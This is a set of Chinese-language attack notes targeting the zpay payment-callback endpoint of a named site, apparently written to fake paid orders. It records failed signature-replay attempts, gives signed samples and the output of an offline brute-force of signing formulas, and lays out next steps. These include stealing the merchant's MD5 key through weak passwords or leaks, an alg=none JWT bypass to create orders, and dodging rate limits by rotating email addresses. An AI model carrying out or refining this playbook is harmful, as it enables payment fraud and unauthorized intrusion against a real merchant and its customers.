# buyai.dev zpay notify 原 sign 精确重放 —— 已证否（负数情报）

## 结论（不要重跑）
`/api/payments/zpay/notify` 对以下 9 类重放**全部**返回 `HTTP/2 400` + 4 字节纯文本 `fail`，
且逐发回查订单 `status=awaiting_payment` / `recharge.state=awaiting_payment` / `secret` 键不存在，
**零落库、零状态翻转**：

| 变体 | 载体 | 结果 |
|---|---|---|
| payment_url 原参数集逐字原样（302B/314B） | 表单 POST | 400 fail |
| 程序解析 JSON 后 byte-exact query | 表单 POST | 400 fail |
| 原 sign + 仅 notify 语义字段（去 type/notify_url/return_url） | 表单 POST | 400 fail |
| 上述 + `trade_status=TRADE_SUCCESS&trade_no=…` | 表单 POST | 400 fail |
| `money` 与 payment_url 一致（130.00） | 表单 POST | 400 fail |
| `money` 与 payment_url 不一致（0.01） | 表单 POST | 400 fail |
| 跨订单/跨商品（130.00 单 与 120.00 单）各发 | 表单 POST | 400 fail |
| 历史单单交叉重放 | 表单 POST | 400 fail |

## 两类回包的区分判据（本面专用）
- **验签失败**：`HTTP/2 400` + `content-type: text/plain; charset=utf-8` + **4 字节 `fail`**，
  响应头带 `cf-ray: …-FRA`、`cf-cache-status: DYNAMIC`、`server-timing: cfOrigin;dur≈270`
  ⇒ 请求穿过 Cloudflare 到达源站应用层，属应用层验签判负。
- **来源 IP 白名单拒绝**：本面**从未出现**——无 403、无 JSON 错误体、无任何
  「来源/IP/白名单」语义文案。看到 403 或 JSON 错误体才当来源拒绝处理。

## 可复用的干净样本（服务端用商户密钥算出，双样本可交叉验证）
```
# 样本A
pid=2025032817172612&type=alipay&out_trade_no=20261111225121783260253177
&notify_url=https%3A%2F%2Fwww.buyai.dev%2Fapi%2Fpayments%2Fzpay%2Fnotify
&return_url=https%3A%2F%2Fwww.buyai.dev%2Fpayment-return
&name=Plus%20iOS%20%E6%9C%88%E5%8D%A1&money=130.00&sign_type=MD5
→ sign=f7a38e7953e80b884f76db5665f84ac5

# 样本B（仅 out_trade_no / name / money 与 A 不同）
pid=2025032817172612&type=alipay&out_trade_no=20261111225600070797199853
&notify_url=https%3A%2F%2Fwww.buyai.dev%2Fapi%2Fpayments%2Fzpay%2Fnotify
&return_url=https%3A%2F%2Fwww.buyai.dev%2Fpayment-return
&name=Plus%20%E8%8F%B2%E5%8C%BA%E6%9C%88%E5%8D%A1&money=120.00&sign_type=MD5
→ sign=9fb8157568a6759cdb264a210bc36bf2
```
A/B 仅三字段变化而 sign 全变 ⇒ 可直接喂给任何新的密钥候选/公式假设做**双样本约束**验证，
**无需再建单**（建单侧受 contact+IP 滑窗限流，成本高）。

## 离线公式穷举结果（本地零发包）
`signformula.py`：对 `pid/type/out_trade_no/notify_url/return_url/name/money/sign_type`
全部 255 个非空子集 × 2 种字段序（字典序/原序）× 6 种拼接形态（raw / urlencode / 尾随 `&` /
`?` 前缀 / `&` 去除），共 3060 组候选串，要求**同时**命中样本 A 与 B：
```
SUBSETS_TESTED= 255
KEYLESS_MD5_HITS= 0
EXTRA_HITS= 0
```
⇒ sign 确由商户密钥参与 MD5，无密钥不可离线预测（与「12142 弱 key 候选零命中」互证）。

## 唯一剩余可行路径
zpay 商户后台（zpayz.cn，pid=2025032817172612）的 **MD5 密钥**：拿到即可对任意回调参数集
构造合法 sign。来源候选 = 商户后台凭据弱口令、配置泄露、源码泄露。
在此之前，本面（notify 洗单 / 离线造签）无剩余手段。

## 复现所需前置（建单链，来自已有弹药条目）
1. `GET /api/catalog` 现取有货商品的 `offer_version` / `price_fen`。
2. `POST /api/recharge/verify`（`alg=none` JWT，session 传 JSON 字符串）→ 200 出 ticket。
3. `POST /api/orders`（带 ticket + 同 email + 现取 offer_version）→ 201，返回 `payment_url`（含 sign）与 `access_token`。
4. 回查必须用建单时下发的 `Authorization: Bearer <access_token>`，缺 token 则 404。
5. 频控：verify 首次即 429 `{"error":"操作频繁，请稍后再试"}`，退避约 45–75s 可恢复，
   且限流键含 contact/email 值域（换新 email 即成功），不是纯 IP。